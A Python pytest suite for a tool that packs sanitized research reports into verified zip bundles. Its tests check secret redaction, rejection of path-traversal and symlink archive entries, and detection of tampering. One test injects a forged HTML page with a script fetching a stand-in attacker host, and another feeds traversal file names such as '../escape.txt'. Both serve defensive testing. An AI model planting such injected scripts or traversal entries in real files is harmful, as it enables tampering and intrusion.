"""Portable review privacy/integrity tests; no private source asset is executed."""
import copy
import hashlib
import json
from pathlib import Path
import zipfile

import pytest

from ghai.realworld.coverage_review_bundle import (BUNDLE_SCHEMA, BundleError, POLICY, build_bundle,
                                                  main, sanitize_report, unpack_bundle, verify_bundle)


def canonical(value):
    return (json.dumps(value, sort_keys=True, separators=(",", ":"), ensure_ascii=True, allow_nan=False) + "\n").encode()


def sha(data): return hashlib.sha256(data).hexdigest()


def report():
    trace = {"schemaVersion": "ghai.recognition-trace/1", "coordinateFrame": "prepared-sheet-pixels", "sourceCoordinateFrame": "exif-oriented-source-pixels",
             "preparedSize": [100, 80], "sourceSize": [200, 160], "sourceToPrepared": [[.5, 0, 0], [0, .5, 0], [0, 0, 1]],
             "processedBounds": [10, 5, 90, 75], "processedSourcePolygon": [[20, 10], [180, 10], [180, 150], [20, 150]], "sourceAreaFraction": .7,
             "counts": {"rawComponents": 2, "afterMorphology": 2, "afterClosure": 2, "extracted": 2, "normalized": 2, "reconstructed": None},
             "candidates": [{"id": "/private/source/candidate", "sourceObjectId": "room-private-name", "stage": "reconstruction", "status": "unresolved",
                             "reason": "reconstruction-unavailable", "geometryBasis": "extracted-polygon", "geometry": {"type": "polygon", "points": [[10, 10], [40, 10], [40, 40], [10, 40]]}, "houseRoomIds": []}],
             "omittedCandidates": 0, "notes": ["/private/owner/SECRET-NOTE.txt"]}
    arm = {"status": "conversion-failed", "metresPerPreparedPixel": None,
           "annotation": {"documentId": "SOURCE-ANNOTATION-SENTINEL", "image": {"width": 100, "height": 80, "file": "/private/source/SECRET-DRAWING.png"},
                          "objects": [{"id": "room-private-name", "label": "room", "geometry": {"type": "polygon", "points": [[10, 10], [40, 10], [40, 40], [10, 40]]}, "attributes": {"name": "SECRET-ROOM-NAME"}}]},
           "provenance": {"preparedSize": [100, 80], "sourceSize": [200, 160], "sourceToPrepared": [[.5, 0, 0], [0, .5, 0], [0, 0, 1]],
                          "sourcePath": "/private/source/SECRET-DRAWING.png", "model": {"checkpoint": "C:\\Users\\Owner\\SECRET-MODEL.pt"}},
           "recognitionTrace": trace, "houseModel": None, "reconstructionFrames": [],
           "warnings": ["Token SECRET-TOKEN at /home/owner/private.png"], "conversionErrors": ["C:\\Users\\Owner\\PRIVATE-PATH.json"],
           "failures": [{"stage": "conversion", "type": "ConversionError", "message": "/home/owner/SECRET-FAILURE.json"}]}
    return {"schemaVersion": "ghai.coverage-isolation-report/1", "researchOnly": True, "trainingAllowed": False, "productionChangesAllowed": False,
            "mode": "oracle", "status": "partial", "problems": ["/home/owner/SECRET-ROOT.txt"],
            "intake": {"source": "RAW-SOURCE-BYTES-SENTINEL", "cache": "NPZ-SENTINEL", "weights": "WEIGHT-BYTES-SENTINEL"},
            "cases": [{"caseId": "owner-case", "familyId": "owner-family", "kind": "synthetic-regression", "status": "completed-with-failures", "problems": [], "arms": {"oracle": arm},
                       "metrics": {"schemaVersion": "ghai.coverage-isolation-case-metrics/1", "caseId": "owner-case", "familyId": "owner-family",
                                   "reference": {"room": {"eligible": False, "declaredComplete": False, "status": "unknown-reference-class", "count": None, "reason": "/private/SECRET-REASON"}}}},
                      {"caseId": "C:\\Users\\Owner\\private-case.png", "familyId": "/private/family", "kind": "genuine", "status": "blocked", "problems": ["SOURCE-MISSING-SECRET"], "arms": {}}]}


def source(tmp_path, value=None):
    path = tmp_path / "private-report.json"
    path.write_bytes(canonical(report() if value is None else value))
    return path


def contents(path):
    with zipfile.ZipFile(path) as archive: return {name: archive.read(name) for name in archive.namelist()}


def rewrite(path, entries, *, extra=None, attrs=None):
    manifest = json.loads(entries["manifest.json"])
    manifest["entries"] = {name: {"bytes": len(entries[name]), "sha256": sha(entries[name])} for name in ("report.json", "review.html")}
    manifest.pop("manifestPayloadSha256", None)
    manifest["manifestPayloadSha256"] = sha(canonical(manifest))
    entries["manifest.json"] = canonical(manifest)
    with zipfile.ZipFile(path, "w") as archive:
        for name, value in {**entries, **(extra or {})}.items():
            info = zipfile.ZipInfo(name);info.create_system = 3;info.external_attr = ((attrs or {}).get(name, 0o100600)) << 16;info.compress_type = zipfile.ZIP_DEFLATED
            archive.writestr(info, value)
        archive.comment = (BUNDLE_SCHEMA + ":" + sha(entries["manifest.json"])).encode()


def test_bundle_exports_only_allowlisted_derived_evidence_and_preserves_blocked_cases(tmp_path):
    pin = tmp_path / "active-model.json";pin.write_bytes(b"UNTOUCHED-SELECTED-PIN")
    image = tmp_path / "private.png";image.write_bytes(b"RAW-PRIVATE-IMAGE-SENTINEL")
    cache = tmp_path / "private.npz";cache.write_bytes(b"RAW-CACHE-SENTINEL")
    original = source(tmp_path);before = {p: p.read_bytes() for p in (pin, image, cache, original)}
    path = tmp_path / "review.zip"
    receipt = build_bundle(original, path)
    entries = contents(path)
    assert set(entries) == {"manifest.json", "report.json", "review.html"}
    combined = b"\n".join(entries.values())
    for secret in (b"SECRET-", b"/private/", b"/home/owner", b"C:\\Users", b"SOURCE-ANNOTATION-SENTINEL", b"RAW-SOURCE-BYTES", b"NPZ-SENTINEL", b"WEIGHT-BYTES", b"room-private-name"):
        assert secret not in combined
    clean = json.loads(entries["report.json"])
    assert clean["reviewPolicy"] == POLICY and POLICY["anonymous"] is False
    assert len(clean["cases"]) == 2 and clean["cases"][1]["status"] == "blocked"
    arm = clean["cases"][0]["arms"]["oracle"]
    assert arm["warningCount"] == arm["conversionErrorCount"] == arm["failureCount"] == arm["diagnosticNoteCount"] == 1
    assert arm["annotation"]["objects"][0]["geometry"]["points"][0] == [10, 10]
    assert clean["cases"][0]["metrics"]["reference"]["room"]["count"] is None
    assert receipt["manifestSha256"] == sha(entries["manifest.json"])
    assert verify_bundle(path)["sha256"] == receipt["sha256"]
    assert {p: p.read_bytes() for p in before} == before
    assert sanitize_report(clean) == clean


def test_output_and_fresh_unpack_are_exclusive_and_no_automatic_html_execution(tmp_path):
    path = tmp_path / "review.zip";build_bundle(source(tmp_path), path)
    before = path.read_bytes()
    with pytest.raises(FileExistsError): build_bundle(tmp_path / "private-report.json", path)
    assert path.read_bytes() == before
    directory = tmp_path / "unpacked"
    receipt = unpack_bundle(path, directory)
    assert receipt["files"] == ["manifest.json", "report.json", "review.html"]
    assert all((directory / name).read_bytes() == data for name, data in contents(path).items())
    with pytest.raises(FileExistsError): unpack_bundle(path, directory)


@pytest.mark.parametrize("name", ["../escape.txt", "/tmp/escape.txt", "C:\\escape.txt", "nested/file.json", "report.json/"])
def test_extra_or_path_shaped_archive_entries_are_rejected_without_unpack(tmp_path, name):
    path = tmp_path / "review.zip";build_bundle(source(tmp_path), path)
    rewrite(path, contents(path), extra={name: b"UNTRUSTED"})
    directory = tmp_path / "unpacked"
    with pytest.raises(BundleError): unpack_bundle(path, directory)
    assert not directory.exists() and not (tmp_path / "escape.txt").exists()


def test_symlink_members_and_filesystem_symlinks_are_rejected(tmp_path):
    path = tmp_path / "review.zip";original = source(tmp_path);build_bundle(original, path)
    rewrite(path, contents(path), attrs={"review.html": 0o120777})
    with pytest.raises(BundleError): verify_bundle(path)
    link = tmp_path / "report-link.json"
    try: link.symlink_to(original)
    except (OSError, NotImplementedError): pytest.skip("Symlink creation unavailable")
    with pytest.raises(BundleError): build_bundle(link, tmp_path / "other.zip")
    link_out = tmp_path / "output-link.zip";link_out.symlink_to(path)
    with pytest.raises(BundleError): build_bundle(original, link_out)


def test_hash_tampering_and_forged_self_signed_html_are_not_trusted(tmp_path):
    path = tmp_path / "review.zip";build_bundle(source(tmp_path), path)
    entries = contents(path);entries["review.html"] = b"<script>fetch('https://evil.invalid')</script>"
    rewrite(path, entries)  # Even correctly recomputed public hashes are not authenticity.
    with pytest.raises(BundleError, match="HTML differs"): verify_bundle(path)
    original = tmp_path / "second.zip";build_bundle(tmp_path / "private-report.json", original)
    entries = contents(original)
    manifest = json.loads(entries["manifest.json"]);manifest["manifestPayloadSha256"] = "0" * 64
    entries["manifest.json"] = canonical(manifest)
    with zipfile.ZipFile(original, "w") as archive:
        for name, data in entries.items():
            info = zipfile.ZipInfo(name);info.external_attr = 0o100600 << 16;info.compress_type = zipfile.ZIP_DEFLATED;archive.writestr(info, data)
        archive.comment = (BUNDLE_SCHEMA + ":" + sha(entries["manifest.json"])).encode()
    with pytest.raises(BundleError, match="integrity"): verify_bundle(original)


@pytest.mark.parametrize("fault", ["schema", "training", "nan", "infinity", "shape", "unknown-frame", "duplicate-case", "oversized-text"])
def test_invalid_reports_do_not_leave_a_bundle(tmp_path, fault):
    value = report()
    if fault == "schema": value["schemaVersion"] = "unknown"
    elif fault == "training": value["trainingAllowed"] = True
    elif fault in ("nan", "infinity"): value["cases"][0]["arms"]["oracle"]["annotation"]["objects"][0]["geometry"]["points"][0][0] = float("nan") if fault == "nan" else float("inf")
    elif fault == "shape": value["cases"][0]["arms"]["oracle"]["annotation"]["objects"][0]["geometry"]["points"] = [[10, 10]]
    elif fault == "unknown-frame": value["cases"][0]["arms"]["oracle"]["recognitionTrace"]["coordinateFrame"] = "different-pixels"
    elif fault == "duplicate-case": value["cases"].append(copy.deepcopy(value["cases"][0]))
    else: value["ignored-secret"] = "x" * 131_073
    original = tmp_path / "report.json";original.write_text(json.dumps(value), encoding="utf-8")
    path = tmp_path / "review.zip"
    with pytest.raises(BundleError): build_bundle(original, path)
    assert not path.exists()


def test_duplicate_json_keys_byte_limits_and_plaintext_path_exceptions_are_blocked(tmp_path, monkeypatch, capsys):
    original = tmp_path / "report.json";original.write_bytes(b'{"schemaVersion":"a","schemaVersion":"b"}')
    with pytest.raises(BundleError): build_bundle(original, tmp_path / "review.zip")
    original.write_bytes(canonical(report()))
    monkeypatch.setattr("ghai.realworld.coverage_review_bundle.MAX_INPUT_BYTES", 10)
    assert main(["--report", str(original), "--out", str(tmp_path / "review.zip")]) == 2
    output = capsys.readouterr().out
    assert str(tmp_path) not in output and "blocked" in output


def test_empty_and_blocked_reports_are_reviewable_without_pipeline_dependencies(tmp_path):
    value = report();value.update(status="blocked", cases=[], metrics=None)
    path = tmp_path / "review.zip";build_bundle(source(tmp_path, value), path)
    assert verify_bundle(path)["caseCount"] == 0
    clean = json.loads(contents(path)["report.json"])
    assert clean["status"] == "blocked" and clean["metrics"] is None


def test_derived_house_keeps_z_axis_and_dimensions_but_omits_source_and_room_names(tmp_path):
    value = report()
    house = {"schemaVersion": 1, "id": "house-private", "name": "SECRET-HOUSE-NAME", "units": "meters", "defaults": {"wallHeight": 3, "wallThickness": .2},
             "walls": [{"id": "w", "start": [0, 0], "end": [10, 0], "exterior": True}], "openings": [],
             "rooms": [{"id": "r", "name": "SECRET-ROOM", "polygon": [[0, 0], [10, 0], [10, 10], [0, 10]]}],
             "roof": {"type": "gable", "pitchDeg": 25, "overhang": .6, "ridgeAxis": "z"}, "source": {"fileName": "/private/SECRET.png"}}
    value["cases"][0]["arms"]["oracle"]["houseModel"] = house
    path = tmp_path / "review.zip";build_bundle(source(tmp_path, value), path)
    clean = json.loads(contents(path)["report.json"])["cases"][0]["arms"]["oracle"]["houseModel"]
    assert clean["roof"]["ridgeAxis"] == "z" and clean["walls"][0]["end"] == [10, 0]
    assert clean["rooms"][0]["name"] == "Room 1" and "source" not in clean
    assert verify_bundle(path)["caseCount"] == 2


def test_normal_unsorted_report_and_canonical_report_produce_identical_verified_entries(tmp_path):
    original = tmp_path / "unsorted.json";original.write_text(json.dumps(report()), encoding="utf-8")
    first, second = tmp_path / "first.zip", tmp_path / "second.zip"
    build_bundle(original, first);build_bundle(source(tmp_path), second)
    assert verify_bundle(first)["caseCount"] == 2
    assert contents(first) == contents(second)


def test_shared_source_alias_is_derived_from_hash_and_raw_unverified_alias_is_not_trusted(tmp_path):
    value = report();base = value["cases"][0]["arms"]["oracle"]
    base["provenance"]["sourceSha256"] = "a" * 64
    value["cases"][0]["arms"]["B"] = copy.deepcopy(base)
    value["cases"][0]["arms"]["C"] = copy.deepcopy(base)
    value["cases"][0]["arms"]["C"]["provenance"]["sourceSha256"] = "b" * 64
    path = tmp_path / "review.zip";build_bundle(source(tmp_path, value), path)
    clean = json.loads(contents(path)["report.json"])
    arms = clean["cases"][0]["arms"]
    assert arms["oracle"]["provenance"]["reviewSourceId"] == arms["B"]["provenance"]["reviewSourceId"]
    assert arms["C"]["provenance"]["reviewSourceId"] != arms["B"]["provenance"]["reviewSourceId"]
    assert b"a" * 64 not in contents(path)["report.json"]
    assert verify_bundle(path)["caseCount"] == 2
    raw = report();raw["cases"][0]["arms"]["oracle"]["provenance"]["reviewSourceId"] = "source-" + "c" * 64
    assert "reviewSourceId" not in sanitize_report(raw)["cases"][0]["arms"]["oracle"]["provenance"]
